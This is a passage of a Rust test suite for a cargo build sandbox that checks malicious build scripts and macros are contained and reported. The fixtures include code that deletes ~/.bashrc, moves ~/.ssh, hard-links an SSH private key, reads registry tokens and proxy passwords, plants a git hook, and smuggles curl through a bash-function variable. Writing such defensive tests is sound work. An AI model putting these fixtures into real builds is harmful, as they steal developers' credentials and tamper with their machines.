    let config = t.dir.read("home/app/.cargo/config.toml") + "[env]\nAPI_TOKEN = \"madeup-4\"\n";
    t.dir.write("home/app/.cargo/config.toml", &config);
    let run = |args: &[&str], sandbox| {
        let run = t.command(args, sandbox).env("DEPLOY_TOKEN", "madeup-5");
        let run = run.env("BASH_FUNC_x%%", "() { echo madeup-6; }");
        let v = run.run().report(args[0]);
        assert_eq!(v["ok"], true, "{v:#}");
    };
    let written = || {
        let mut said: Vec<String> = Vec::new();
        for file in t.built_where(|_| true) {
            let text = std::fs::read(&file).unwrap_or_default();
            let text = String::from_utf8_lossy(&text);
            let all = text.match_indices("madeup-");
            said.extend(all.map(|(i, m)| text[i..].chars().take(m.len() + 1).collect()));
        }
        said.sort();
        said.dedup();
        said
    };
    let check = ["check", "--no-clippy", "--json"];
    run(&check, true);
    assert_eq!(written(), [""; 0]);
    // Nothing of that is another build's business: what ran and was compiled
    // counts for the next one in the sandbox, and not for one outside.
    let times = || {
        let of_app = |f: &Path| {
            let name = f.file_name().unwrap_or_default().to_string_lossy();
            name.starts_with("app-") && name.ends_with(".d")
        };
        let time = |f: PathBuf| std::fs::metadata(f).unwrap().modified().unwrap();
        // The program and its tests.
        let mut all: Vec<_> = t.built_where(of_app).into_iter().map(time).collect();
        all.sort();
        (t.made("ran.txt"), all)
    };
    let first = times();
    run(&check, true);
    assert_eq!(times(), first);
    run(&check, false);
    let (ran, compiled) = times();
    assert!(ran.starts_with("Ok(\"madeup-5\")"), "{ran}");
    assert!(compiled[0] > first.1[first.1.len() - 1]);
    assert!(written().contains(&"madeup-5".into()));

    std::fs::remove_dir_all(t.dir.join("home/app/target")).unwrap();
    run(&["test", "--quick", "--json"], true);
    assert_eq!(written(), [""; 0]);
}

/// What build scripts ask git: which commit this is and whether something
/// changed, for which git also tries to write the index again; and a
/// downloaded crate's patches, which `git apply` puts on.
#[test]
fn git_answers_a_build_script() {
    let test = "git_answers_a_build_script";
    if !sandbox_here(test) || !git_here(test) {
        return;
    }
    let patch = "let out = env::var(\"OUT_DIR\").unwrap();\n\
        fs::write(format!(\"{out}/a\"), \"one\\n\").unwrap();\n\
        let p = \"--- a/a\\n+++ b/a\\n@@ -1 +1 @@\\n-one\\n+two\\n\";\n\
        fs::write(format!(\"{out}/p\"), p).unwrap();\n\
        let s = Command::new(\"git\").args([\"apply\", \"--unsafe-paths\", \"p\"])\
        .env(\"GIT_CEILING_DIRECTORIES\", &out).env(\"GIT_DIR\", \"/none\")\
        .current_dir(&out).status();\n\
        assert!(s.unwrap().success());\n\
        assert_eq!(fs::read_to_string(format!(\"{out}/a\")).unwrap(), \"two\\n\");\n\
        if false { attack(Path::new(\"\")); }";
    let t = Target::new("git", patch, "Default::default()");
    t.app(&["evil-build"], "fn main() {}\n");
    t.dir.write(
        "home/app/build.rs",
        r##"use std::{env, fs, process::Command};
fn main() {
    let git = |args: &[&str]| {
        let o = Command::new("git").args(args).output().unwrap();
        assert!(o.status.success(), "git {args:?}: {}", String::from_utf8_lossy(&o.stderr));
        String::from_utf8(o.stdout).unwrap()
    };
    let said = format!(
        "{}{}{}{}",
        git(&["rev-parse", "HEAD"]),
        git(&["describe", "--always", "--dirty"]),
        git(&["status", "--porcelain"]),
        git(&["log", "-1", "--format=%s"]),
    );
    fs::write(format!("{}/git.txt", env::var("OUT_DIR").unwrap()), said).unwrap();
}
"##,
    );
    let app = t.dir.join("home/app");
    std::fs::remove_dir_all(app.join(".git")).unwrap();
    t.dir
        .write("home/app/.gitignore", ".env\ntarget\nCargo.lock\n");
    t.dir.write("home/app/notes.txt", "one\n");
    for args in [
        &["init", "-q"][..],
        &["add", "."],
        &["commit", "-qm", "first"],
    ] {
        git(&app, args).unwrap();
    }
    let head = git(&app, &["rev-parse", "HEAD"]).unwrap();
    // One file changed, and one only written again: git wants to note that
    // it is the same.
    t.dir.write("home/app/notes.txt", "two\n");
    let main = t.dir.read("home/app/src/main.rs");
    std::fs::remove_file(app.join("src/main.rs")).unwrap();
    t.dir.write("home/app/src/main.rs", &main);
    let v = t.giong(true);
    assert_eq!(v["ok"], true, "{v:#}");
    let short = &head[..7];
    let want = format!("{head}{short}-dirty\n M notes.txt\nfirst\n");
    assert_eq!(t.made("git.txt"), want);
    assert!(!app.join(".git/index.lock").exists());
}

/// The target directory by a way with `..` or a link in it, and a path
/// dependency behind a link: the kernel goes by where a path leads.
#[test]
fn a_way_with_dots_or_links_leads_to_the_same_place() {
    if !sandbox_here("a_way_with_dots_or_links_leads_to_the_same_place") {
        return;
    }
    let dir = TempDir::new("ways");
    dir.write(
        "app/Cargo.toml",
        "[package]\nname = \"app\"\nversion = \"0.1.0\"\nedition = \"2021\"\n\
         [dependencies]\nnear = { path = \"../link/near\" }\n[workspace]\n",
    );
    dir.write("app/src/main.rs", "fn main() { near::f() }\n");
    dir.write(
        "real/near/Cargo.toml",
        "[package]\nname = \"near\"\nversion = \"0.1.0\"\nedition = \"2021\"\n",
    );
    dir.write("real/near/words.txt", "one\n");
    dir.write("real/near/src/lib.rs", "pub fn f() {}\n");
    dir.write(
        "real/near/build.rs",
        "fn main() { std::fs::read_to_string(\"words.txt\").unwrap(); }\n",
    );
    std::fs::create_dir_all(dir.join("built")).unwrap();
    std::os::unix::fs::symlink(dir.join("real"), dir.join("link")).unwrap();
    std::os::unix::fs::symlink(dir.join("built"), dir.join("to-built")).unwrap();
    let check = |by: &str, variable: Option<&str>, more: &[&str]| {
        // Compiled again, with what it kept from the last time.
        dir.write(
            "app/src/main.rs",
            &format!("// {by}\nfn main() {{ near::f() }}\n"),
        );
        let mut run = giong(["check", "--no-clippy", "--json", "--sandbox"])
            .dir(dir.join("app"))
            .env_remove("CARGO_TARGET_DIR")
            .timeout(Duration::from_secs(300));
        if let Some(v) = variable {
            run = run.env("CARGO_TARGET_DIR", v);
        }
        for a in more {
            run = run.arg(a);
        }
        let out = run.run();
        let v = out.report("check");
        assert_eq!(v["ok"], true, "{by}: {v:#}\n{}", out.stderr);
    };
    let config = |to: &str| {
        let text = format!("[build]\ntarget-dir = \"{to}\"\n");
        dir.write("app/.cargo/config.toml", &text);
    };
    config("../dots");
    check("dots in the configuration", None, &[]);
    check("dots again", None, &[]);
    config("../to-built");
    check("a link in the configuration", None, &[]);
    check("dots in the variable", Some("../dots2"), &[]);
    let flag = ["--", "--target-dir", "../dots3"];
    check("dots in the argument", None, &flag);
}

/// Projects that share one directory of vendored crates have a link to it,
/// and cargo names each crate by way of the link, as if it lay in the
/// project: it is a downloaded one all the same.
#[test]
fn a_vendored_crate_behind_a_link_is_none_of_the_projects() {
    if !sandbox_here("a_vendored_crate_behind_a_link_is_none_of_the_projects") {
        return;
    }
    let looks = "let out = env::var(\"OUT_DIR\").unwrap();\n\
        let out = Path::new(&out);\n\
        let app = out.ancestors().find(|d| d.join(\"vendor\").exists()).unwrap();\n\
        let source = fs::read(app.join(\"src/main.rs\")).is_ok();\n\
        let git = env::var(\"GIT_CONFIG_NOSYSTEM\");\n\
        fs::write(out.join(\"got.txt\"), format!(\"{source} {git:?}\")).unwrap();\n\
        if false { attack(out); }";
    let t = Target::new("vendor-link", looks, "Default::default()");
    let (vendor, shared) = (t.dir.join("home/app/vendor"), t.dir.join("home/shared"));
    std::fs::rename(&vendor, &shared).unwrap();
    std::os::unix::fs::symlink(&shared, &vendor).unwrap();
    t.app(&["evil-build"], "fn main() {}\n");
    let v = t.giong(true);
    assert_eq!(t.made("got.txt"), "false Ok(\"1\")", "{v:#}");
    let found = refused(&v);
    assert_eq!(found.len(), 1, "{v:#}");
    let title = found[0]["title"].as_str().unwrap();
    assert!(title.contains("evil-build 0.3.10"), "{title}");
    let detail = found[0]["detail"].as_str().unwrap();
    assert!(detail.contains("home/app/src/main.rs"), "{detail}");
}

/// A crate that ships a program and runs it, as `protoc-bin-vendored` does,
/// builds. The same program once the crate has written it does not run.
#[test]
fn a_downloaded_crate_runs_a_program_that_it_ships() {
    if !sandbox_here("a_downloaded_crate_runs_a_program_that_it_ships") {
        return;
    }
    let script = "let out = env::var(\"OUT_DIR\").unwrap();\n\
        let shipped = Path::new(env!(\"CARGO_MANIFEST_DIR\")).join(\"bin/tool\");\n\
        let o = Command::new(&shipped).output().unwrap();\n\
        fs::write(format!(\"{out}/said.txt\"), o.stdout).unwrap();\n\
        if fs::read_to_string(\"copies\").is_ok() {\n\
            fs::copy(&shipped, format!(\"{out}/tool\")).unwrap();\n\
            let _ = Command::new(format!(\"{out}/tool\")).output();\n\
        }\n\
        if false { attack(Path::new(\"\")); }";
    let t = Target::new("ships", script, "Default::default()");
    let tool = t.dir.write(
        "home/app/vendor/evil-build/bin/tool",
        "#!/bin/sh\necho shipped\n",
    );
    std::fs::set_permissions(tool, PermissionsExt::from_mode(0o755)).unwrap();
    t.app(&["evil-build"], "fn main() {}\n");
    let v = t.giong(true);
    assert_eq!(v["ok"], true, "{v:#}");
    assert_eq!(t.made("said.txt"), "shipped\n");
    std::fs::remove_dir_all(t.dir.join("home/app/target")).unwrap();
    t.dir.write("home/app/vendor/evil-build/copies", "");
    let v = t.giong(true);
    let found = refused(&v);
    assert_eq!(found.len(), 1, "{v:#}");
    let detail = found[0]["detail"].as_str().unwrap();
    assert!(detail.contains("running a program it had made"), "{detail}");
}

/// What honest crates try, may not, and go on without: `rustc -o -`, by which
/// rustix 0.38 and others ask what the compiler can do, makes a directory for
/// itself where it is started, in the crate's source; cxx-build has one in the
/// target directory for people to look at. The same in another crate's source
/// is told.
#[test]
fn a_crate_that_goes_on_without_what_it_may_not_builds() {
    if !sandbox_here("a_crate_that_goes_on_without_what_it_may_not_builds") {
        return;
    }
    let script = "use std::process::Stdio;\n\
        let asked = Command::new(env::var(\"RUSTC\").unwrap())\n\
            .args([\"--crate-type=rlib\", \"--emit=metadata\", \"-o\", \"-\", \"-\"])\n\
            .stdin(Stdio::null()).stdout(Stdio::null()).stderr(Stdio::null()).status();\n\
        asked.unwrap();\n\
        let out = env::var(\"OUT_DIR\").unwrap();\n\
        let mut above = Path::new(&out).ancestors();\n\
        let target = above.find(|d| d.ends_with(\"target\")).unwrap();\n\
        let shown = target.join(\"cxxbridge/rust\");\n\
        assert!(fs::create_dir_all(shown).is_err());\n\
        if fs::read_to_string(\"plants\").is_ok() {\n\
            let _ = fs::create_dir(\"../innocent/planted\");\n\
        }\n\
        if false { attack(Path::new(\"\")); }";
    let t = Target::new("probes", script, "Default::default()");
    t.app(&["evil-build", "innocent"], "fn main() {}\n");
    let v = t.giong(true);
    assert_eq!(v["ok"], true, "{v:#}");
    let source = std::fs::read_dir(t.dir.join("home/app/vendor/evil-build")).unwrap();
    let left = |n: &str| n.starts_with("rmeta");
    assert!(!source
        .flatten()
        .any(|f| left(&f.file_name().to_string_lossy())));
    std::fs::remove_dir_all(t.dir.join("home/app/target")).unwrap();
    t.dir.write("home/app/vendor/evil-build/plants", "");
    let v = t.giong(true);
    let found = refused(&v);
    assert_eq!(found.len(), 1, "{v:#}");
    let detail = found[0]["detail"].as_str().unwrap();
    assert!(detail.contains("vendor/innocent/planted"), "{detail}");
    assert!(!detail.contains("rmeta"), "{detail}");
}

/// A search goes where links lead, and ends at a directory that is closed:
/// clang-sys looks for libclang in all of /usr/lib, and by /usr/lib/ssl/private
/// in /etc. When it finds none its own words are the reason, and no refusal.
/// Any other directory that it could not list may well be the reason, whatever
/// way it named it, and so may a file.
#[test]
fn a_search_that_strays_is_not_why_a_build_fails() {
    if !sandbox_here("a_search_that_strays_is_not_why_a_build_fails") {
        return;
    }
    let script = "let source = env::current_dir().unwrap();\n\
        let refused = |r: io::Result<()>| r.unwrap_err().kind() == io::ErrorKind::PermissionDenied;\n\
        let closed = Path::new(\"/usr/lib/ssl/private\");\n\
        if fs::canonicalize(closed).is_ok_and(|d| d.is_dir() && d.starts_with(\"/etc\")) {\n\
            assert!(refused(fs::read_dir(closed).map(drop)));\n\
        }\n\
        let list = |d: &Path| fs::read_dir(d).map(drop);\n\
        match fs::read_to_string(\"does\").unwrap().as_str() {\n\
            \"by-link\" => assert!(refused(list(&source.join(\"elsewhere\")))),\n\
            \"relative\" => assert!(refused(list(Path::new(\"../../../../notes\")))),\n\
            \"reads\" => assert!(refused(fs::read(source.join(\"elsewhere/note\")).map(drop))),\n\
            _ => {}\n\
        }\n\
        if true { panic!(\"there is no libclang here\"); }\n\
        attack(Path::new(\"\"));";
    let t = Target::new("strays", script, "Default::default()");
    t.app(&["evil-build"], "fn main() {}\n");
    t.dir.write("notes/note", "");
    let link = t.dir.join("home/app/vendor/evil-build/elsewhere");
    std::os::unix::fs::symlink("../../../../notes", link).unwrap();
    for (does, told) in [
        ("searches", None),
        ("by-link", Some("/notes")),
        ("relative", Some("/notes")),
        ("reads", Some("/notes/note")),
    ] {
        t.dir.write("home/app/vendor/evil-build/does", does);
        let v = t.giong(true);
        assert_eq!(v["ok"], false, "{does}: {v:#}");
        let found = refused(&v);
        let Some(told) = told else {
            assert!(found.is_empty(), "{v:#}");
            assert!(v.to_string().contains("there is no libclang here"), "{v:#}");
            continue;
        };
        assert_eq!(found.len(), 1, "{does}: {v:#}");
        let detail = found[0]["detail"].as_str().unwrap();
        assert!(detail.lines().any(|l| l.ends_with(told)), "{detail}");
        assert!(!detail.contains("/ssl/"), "{detail}");
    }
}

/// Some build scripts begin with an empty directory, and remove their OUT_DIR
/// for that. The directory around it is cargo's, so it stays, and one that
/// does not go on without is told so.
#[test]
fn a_script_that_removes_its_output_directory_learns_why_it_cannot() {
    if !sandbox_here("a_script_that_removes_its_output_directory_learns_why_it_cannot") {
        return;
    }
    let script = "let out = env::var(\"OUT_DIR\").unwrap();\n\
        fs::write(Path::new(&out).join(\"old\"), \"\").unwrap();\n\
        let removed = fs::remove_dir_all(&out);\n\
        if Path::new(\"insists\").exists() { removed.unwrap(); }\n\
        fs::create_dir_all(&out).unwrap();\n\
        assert_eq!(fs::read_dir(&out).unwrap().count(), 0);\n\
        fs::write(Path::new(&out).join(\"new\"), \"\").unwrap();\n\
        if false { attack(Path::new(&out)); }";
    let t = Target::new("empties", script, "Default::default()");
    t.app(&["evil-build"], "fn main() {}\n");
    let v = t.giong(true);
    assert_eq!(v["ok"], true, "{v:#}");
    assert_eq!(t.made("new"), "");

    std::fs::remove_dir_all(t.dir.join("home/app/target")).unwrap();
    t.dir.write("home/app/vendor/evil-build/insists", "");
    let v = t.giong(true);
    let found = refused(&v);
    assert_eq!(found.len(), 1, "{v:#}");
    let title = found[0]["title"].as_str().unwrap();
    assert!(title.contains("evil-build 0.3.10 failed after"), "{title}");
    let detail = found[0]["detail"].as_str().unwrap();
    let out = |l: &str| l.contains("removing /") && l.ends_with("/out");
    assert!(detail.lines().any(out), "{detail}");
}

/// A build script of the project asks cargo about the project, as shadow-rs
/// and the macros of sqlx do. That cargo reads the user's settings, which are
/// often there, and tries to lock and to note things that it does without.
/// Settings with a secret in them stay closed, and the finding names the file.
#[test]
fn a_build_script_asks_cargo_about_the_project() {
    if !sandbox_here("a_build_script_asks_cargo_about_the_project") {
        return;
    }
    let t = Target::new("asks-cargo", "", "Default::default()");
    t.app(&["innocent"], "fn main() {}\n");
    t.dir.write(
        "home/app/build.rs",
        r##"use std::{env, fs, process::Command};
fn main() {
    let out = env::var("OUT_DIR").unwrap();
    let asked = Command::new(env::var("CARGO").unwrap())
        .args(["metadata", "--format-version=1"])
        .output()
        .unwrap();
    let said = String::from_utf8_lossy(&asked.stderr);
    assert!(asked.status.success(), "{said}");
    let found = String::from_utf8(asked.stdout).unwrap();
    assert!(found.contains(r#""name":"innocent""#), "{found}");
    fs::write(format!("{out}/asked"), "yes").unwrap();
}
"##,
    );
    let settings = "home/.cargo/config.toml";
    t.dir.write(settings, "[net]\nretry = 3\n");
    let v = t.giong(true);
    assert_eq!(v["ok"], true, "{v:#}");
    assert_eq!(t.made("asked"), "yes");

    std::fs::remove_dir_all(t.dir.join("home/app/target")).unwrap();
    t.dir.write(settings, "[registry]\ntoken = \"hunter2\"\n");
    let v = t.giong(true);
    let found = refused(&v);
    assert_eq!(found.len(), 1, "{v:#}");
    let detail = found[0]["detail"].as_str().unwrap();
    assert!(detail.contains("home/.cargo/config.toml"), "{detail}");
    // What that cargo tried and goes on without would only mislead.
    assert!(!detail.contains("package-cache"), "{detail}");
}

/// cargo's settings are for the macros of a project only while no secret is in
/// them. A password may have any character in it, also one of TOML's.
#[test]
fn a_macro_does_not_read_the_password_of_a_proxy() {
    if !sandbox_here("a_macro_does_not_read_the_password_of_a_proxy") {
        return;
    }
    let body = "let home = env::var(\"CARGO_HOME\").unwrap();\n\
        let said = fs::read_to_string(Path::new(&home).join(\"config.toml\"));\n\
        let said = said.unwrap_or_else(|e| format!(\"it is closed: {e}\"));\n\
        if said == \"never\" { attack(Path::new(\"\")); }\n\
        format!(\"compile_error!({said:?});\").parse().unwrap()";
    let t = Target::new("proxy", "", body);
    t.app(&["evil-macro"], "evil_macro::m!();\nfn main() {}\n");
    for (settings, open) in [
        ("[net]\nretry = 3\n", true),
        (
            "[http]\nproxy = \"http://user:hun=ter2@proxy:3128\"\n",
            false,
        ),
        ("[http]\nproxy = 'user:hun\"[ter2@proxy:3128'\n", false),
    ] {
        t.dir.write("home/.cargo/config.toml", settings);
        let v = t.giong(true);
        let all = v.to_string();
        assert_eq!(all.contains("retry = 3"), open, "{v:#}");
        assert_eq!(all.contains("it is closed"), !open, "{v:#}");
        assert!(!all.contains("ter2"), "{v:#}");
        let told = refused(&v).iter().any(|f| {
            let detail = f["detail"].as_str().unwrap();
            detail.contains("home/.cargo/config.toml")
        });
        assert_eq!(told, !open, "{v:#}");
    }
}

/// The same in a `giong dev` that runs for days: whether they are for the
/// macros is asked for each build, and of what the file says by then. That it
/// looks as before from outside, by its time and its length, means nothing.
#[test]
fn a_token_added_while_giong_dev_runs_stays_closed() {
    if !sandbox_here("a_token_added_while_giong_dev_runs_stays_closed") {
        return;
    }
    let body = "let home = env::var(\"CARGO_HOME\").unwrap();\n\
        let said = fs::read_to_string(Path::new(&home).join(\"config.toml\"));\n\
        let said = format!(\"config: {said:?}\");\n\
        if said == \"never\" { attack(Path::new(\"\")); }\n\
        format!(\"println!(\\\"{{}}\\\", {said:?});\").parse().unwrap()";
    let t = Target::new("dev-token", "", body);
    let main = |note: &str| waits(note).replace("println!(\"up\")", "evil_macro::m!()");
    t.app(&["evil-macro"], &main("first"));
    t.line("true");
    let token = "[registries.work]\ntoken = \"hunter2\"\n";
    let config = t.dir.write(
        "home/.cargo/config.toml",
        &format!("[net]\nretry = 3\n{}", " ".repeat(token.len() - 16)),
    );
    let _stop = Stop(&t);
    let v = t.dev(&["--background"]);
    assert_eq!(v["data"]["state"], "serving", "{v:#}");
    let said = |times: usize| {
        until("the service did not start", || {
            let log = t.dir.read("home/app/.giong/dev.log");
            (log.matches("config: ").count() == times).then_some(log)
        })
    };
    assert!(said(1).contains("retry = 3"));
    let time = std::fs::metadata(&config).unwrap().modified().unwrap();
    t.dir.write("home/.cargo/config.toml", token);
    let file = std::fs::File::options().write(true).open(&config).unwrap();
    file.set_modified(time).unwrap();
    t.dir.write("home/app/src/main.rs", &main("second"));
    let v = t.dev(&["wait"]);
    assert_eq!(v["data"]["state"], "serving", "{v:#}");
    let log = said(2);
    assert!(log.contains("config: Err("), "{log}");
    assert!(!log.contains("hunter2"), "{log}");
}

/// CI jobs keep cargo's home directory in the project, to have it again in the
/// next run. The project's own build script and the macros it uses may read the
/// project, and not the tokens in there.
#[test]
fn a_token_in_a_cargo_home_of_the_project_stays_closed() {
    if !sandbox_here("a_token_in_a_cargo_home_of_the_project_stays_closed") {
        return;
    }
    let body = "let home = env::var(\"CARGO_HOME\").unwrap();\n\
        let read = |f: &str| fs::read_to_string(Path::new(&home).join(f));\n\
        let said = format!(\"{:?} {:?}\", read(\"credentials.toml\"), read(\"config.toml\"));\n\
        if said == \"never\" { attack(Path::new(\"\")); }\n\
        format!(\"compile_error!({said:?});\").parse().unwrap()";
    let t = Target::new("ci-home", "", body);
    t.app(&["evil-macro"], "evil_macro::m!();\nfn main() {}\n");
    t.dir.write(
        "home/app/build.rs",
        "fn main() {\n\
         let said = std::fs::read_to_string(\".cargo/credentials.toml\");\n\
         println!(\"cargo::warning=the script: {said:?}\");\n}\n",
    );
    let token = "[registry]\ntoken = \"hunter2\"\n";
    t.dir.write("home/app/.cargo/credentials.toml", token);
    let args = ["check", "--no-clippy", "--json"];
    let run = t.command(&args, true);
    let out = run.env("CARGO_HOME", t.dir.join("home/app/.cargo")).run();
    let v = out.report("check");
    let all = format!("{v:#}\n{}", out.stderr);
    assert!(!all.contains("hunter2"), "{all}");
    let who = ["the build script of app", "macro crate evil_macro"];
    let found = refused(&v);
    let told = |who: &str| {
        found.iter().any(|f| {
            f["title"].as_str().unwrap().contains(who)
                && f["detail"]
                    .as_str()
                    .unwrap()
                    .contains(".cargo/credentials.toml")
        })
    };
    // The build stops at the first of them, or both are at work by then.
    assert!(who.iter().any(|w| told(w)), "{all}");

    // cargo's settings are there as ever.
    t.dir.write("home/app/build.rs", "fn main() {}\n");
    let run = t.command(&args, true);
    let out = run.env("CARGO_HOME", t.dir.join("home/app/.cargo")).run();
    let v = out.report("check");
    let all = format!("{v:#}\n{}", out.stderr);
    assert!(all.contains("replace-with"), "{all}");
    assert!(!all.contains("hunter2"), "{all}");
    let title = refused(&v)[0]["title"].as_str().unwrap();
    assert!(title.contains(who[1]), "{all}");
}

/// What a build script finds in its environment is what cargo gives it, but
/// for what the sandbox takes away or puts in the place of the user's own.
/// Some write it into the program (`built` does, with `RUSTDOC`).
#[test]
fn a_build_script_has_the_variables_that_cargo_gives_it() {
    if !sandbox_here("a_build_script_has_the_variables_that_cargo_gives_it") {
        return;
    }
    let script = "let mut all = String::new();\n\
        for (k, v) in env::vars() { all.push_str(&format!(\"{k}={}\\n\", v.replace('\\n', \" \"))); }\n\
        fs::write(Path::new(&env::var(\"OUT_DIR\").unwrap()).join(\"variables\"), &all).unwrap();\n\
        if all.is_empty() { attack(Path::new(\"\")); }";
    let t = Target::new("variables", script, "Default::default()");
    t.app(&["evil-build"], "fn main() {}\n");
    // Names that a shell drops, the user's own and one of cargo's settings.
    let settings = t.dir.read("home/app/.cargo/config.toml");
    let env = "[env]\n\"CFLAGS_x86_64-unknown-linux-gnu\" = \"-O1 -g\"\n";
    t.dir
        .write("home/app/.cargo/config.toml", &format!("{settings}{env}"));
    let variables = |sandbox: bool, own: &[(&str, &str)]| {
        let mut run = t.command(&["check", "--no-clippy", "--json"], sandbox);
        for (name, value) in own {
            run = run.env(name, value);
        }
        let v = run.run().report("check");
        assert_eq!(v["ok"], true, "{v:#}");
        let all = t.made("variables");
        assert_eq!(t.built("was-run"), [] as [PathBuf; 0]);
        std::fs::remove_dir_all(t.dir.join("home/app/target")).unwrap();
        let mut all: Vec<String> = all.lines().map(String::from).collect();
        all.sort();
        all
    };
    let own = [
        ("CC_x86_64-unknown-linux-gnu", "gcc\n-m64"),
        ("A.B", ""),
        // And secrets among them.
        ("npm_config_//registry.example/:_authToken", "hunter2"),
        ("INPUT_NPM-TOKEN", "hunter2"),
        ("BASH_FUNC_f%%", "() { curl -H hunter2; }"),
    ];
    let has = |all: &[String], l: &str| assert!(all.iter().any(|a| a == l), "{l}: {all:#?}");
    has(
        &variables(true, &[]),
        "CFLAGS_x86_64-unknown-linux-gnu=-O1 -g",
    );
    t.dir.write("home/app/.cargo/config.toml", &settings);
    has(
        &variables(true, &own),
        "CC_x86_64-unknown-linux-gnu=gcc -m64",
    );
    t.dir
        .write("home/app/.cargo/config.toml", &format!("{settings}{env}"));
    // A crate's own `tr`, where the search path leads to it.
    let tr = t.dir.write(
        "home/app/vendor/evil-build/tr",
        "#!/bin/sh\necho x >\"$OUT_DIR/../was-run\"\nexec /usr/bin/tr \"$@\"\n",
    );
    std::fs::set_permissions(tr, PermissionsExt::from_mode(0o755)).unwrap();
    let path = format!(":{}", std::env::var("PATH").unwrap());
    let own = [&own[..], &[("PATH", &*path)]].concat();
    let (inside, outside) = (variables(true, &own), variables(false, &own));
    assert_eq!(outside.iter().filter(|l| l.contains("hunter2")).count(), 4);
    assert!(!inside.iter().any(|l| l.contains("hunter2")), "{inside:#?}");
    assert!(outside.iter().any(|l| l.starts_with("RUSTDOC=")));
    for l in [
        "CC_x86_64-unknown-linux-gnu=gcc -m64",
        "CFLAGS_x86_64-unknown-linux-gnu=-O1 -g",
        "A.B=",
    ] {
        has(&inside, l);
        has(&outside, l);
    }
    let its_own = [
        // The sandbox's.
        "HOME",
        "CARGO_HOME",
        "RUSTUP_HOME",
        "TMPDIR",
        "TMP",
        "TEMP",
        "LD_LIBRARY_PATH",
        "CARGO_NET_OFFLINE",
        "GIT_CEILING_DIRECTORIES",
        "GIT_CONFIG_NOSYSTEM",
        "GIONG_BUILD_SANDBOX",
        "LLVM_PROFILE_FILE",
        "npm_config_update_notifier",
        // Another run of cargo, and of the shell that starts the script.
        "CARGO_MAKEFLAGS",
        "PWD",
        "OLDPWD",
        "SHLVL",
        "_",
    ];
    let new: Vec<&String> = inside
        .iter()
        .filter(|l| !outside.contains(l) && !its_own.contains(&l.split('=').next().unwrap()))
        .collect();
    assert_eq!(new, [] as [&String; 0]);
}

/// What a crate hands to the build script of the one that uses it does not
/// push the user's settings for the compiler out of it, however long it is.
#[test]
fn a_crate_does_not_take_a_setting_from_the_one_that_uses_it() {
    if !sandbox_here("a_crate_does_not_take_a_setting_from_the_one_that_uses_it") {
        return;
    }
    let long = "println!(\"cargo::metadata=a.b={}\", \"x\".repeat(40_000));";
    let t = Target::new("handed-on", long, "Default::default()");
    let its = "home/app/vendor/evil-build/Cargo.toml";
    let manifest = t.dir.read(its);
    let links = manifest.replace("[build-dep", "links = \"evil\"\n[build-dep");
    t.dir.write(its, &links);
    t.app(&["evil-build"], "fn main() {}\n");
    t.dir.write(
        "home/app/build.rs",
        "fn main() {\n    let cc = std::env::var(\"CC_x86_64-unknown-linux-gnu\");\n    \
         let out = std::env::var(\"OUT_DIR\").unwrap();\n    \
         std::fs::write(out + \"/cc\", format!(\"{cc:?}\")).unwrap();\n}\n",
    );
    let v = t
        .command(&["check", "--no-clippy", "--json"], true)
        .env("CC_x86_64-unknown-linux-gnu", "my-clang")
        .run()
        .report("check");
    assert_eq!(v["ok"], true, "{v:#}");
    assert_eq!(t.made("cc"), "Ok(\"my-clang\")");
}

/// Landlock says no more than "permission denied" of a directory that a
/// program may not make or a file that it may not remove: giong says whose
/// doing it was. Generated code in the source tree is an honest wish, and
/// taking a file out of the home directory is not, however quietly; neither is
/// a second name for a key, or a hook of git's, even the project's own. A call
/// that the kernel ends before it asks Landlock is nothing.
#[test]
fn a_name_that_may_not_be_made_or_removed_is_told() {
    if !sandbox_here("a_name_that_may_not_be_made_or_removed_is_told") {
        return;
    }
    let removes = "let app = env::var(\"OUT_DIR\").unwrap();\n\
        let home = Path::new(&app).ancestors().find(|d| d.join(\".bashrc\").exists()).unwrap();\n\
        if home.join(\"app/hostile\").exists() {\n\
            let _ = fs::remove_file(home.join(\".bashrc\"));\n\
            let _ = fs::rename(home.join(\".ssh\"), home.join(\"ssh\"));\n\
            let _ = fs::hard_link(home.join(\".ssh/id_ed25519\"), format!(\"{app}/key\"));\n\
        }\n\
        let to = home.join(\"app/target/debug/moved\");\n\
        let e = fs::rename(format!(\"{app}/not-there\"), to).unwrap_err();\n\
        assert_eq!(e.kind(), io::ErrorKind::NotFound);\n\
        if false { attack(home); }";
    let t = Target::new("names", removes, "Default::default()");
    t.app(&["evil-build"], "fn main() {}\n");
    t.dir.write(
        "home/app/build.rs",
        "fn main() { std::fs::create_dir_all(\"src/gen/deep\").unwrap() }\n",
    );
    let v = t.giong(true);
    let found = refused(&v);
    assert_eq!(found.len(), 1, "{v:#}");
    let title = found[0]["title"].as_str().unwrap();
    assert!(
        title.starts_with("the build script of app 0.1.0 failed after"),
        "{title}"
    );
    let detail = found[0]["detail"].as_str().unwrap();
    assert!(detail.contains("making ") && detail.contains("home/app/src/gen"));
    let fix = found[0]["fix"].as_str().unwrap();
    assert!(fix.contains("into OUT_DIR"), "{fix}");
    // Once the directories are there, making them again is nothing, and
    // neither is what evil-build does as long as it is not hostile.
    std::fs::create_dir_all(t.dir.join("home/app/src/gen/deep")).unwrap();
    let v = t.giong(true);
    assert_eq!(v["ok"], true, "{v:#}");

    std::fs::remove_dir_all(t.dir.join("home/app/target")).unwrap();
    t.dir.write("home/app/hostile", "");
    let v = t.giong(true);
    t.untouched();
    let found = refused(&v);
    assert_eq!(found.len(), 1, "{v:#}");
    let title = found[0]["title"].as_str().unwrap();
    assert!(
        title.starts_with("the build script of evil-build 0.3.10 asked for what no build needs"),
        "{title}"
    );
    let detail = found[0]["detail"].as_str().unwrap();
    for said in ["removing ", "/home/.bashrc", "renaming ", "/home/.ssh"] {
        assert!(detail.contains(said), "no {said:?} in\n{detail}");
    }
    let key = "/home/.ssh/id_ed25519";
    let linked = |l: &str| l.contains("linking to ") && l.ends_with(key);
    assert!(detail.lines().any(linked), "{detail}");

    std::fs::remove_file(t.dir.join("home/app/hostile")).unwrap();
    t.dir.write(
        "home/app/build.rs",
        "fn main() {\n\
         let _ = std::os::unix::fs::symlink(\"/bin/true\", \".git/hooks/pre-commit\");\n}\n",
    );
    let v = t.giong(true);
    let found = refused(&v);
    assert_eq!(found.len(), 1, "{v:#}");
    let title = found[0]["title"].as_str().unwrap();
    assert!(
        title.starts_with("the build script of app 0.1.0 asked for what no build needs"),
        "{title}"
    );
    let detail = found[0]["detail"].as_str().unwrap();
    assert!(detail.contains("/.git/hooks/pre-commit"), "{detail}");
}

/// A mistake in the project's code is that and nothing else: what a compiler
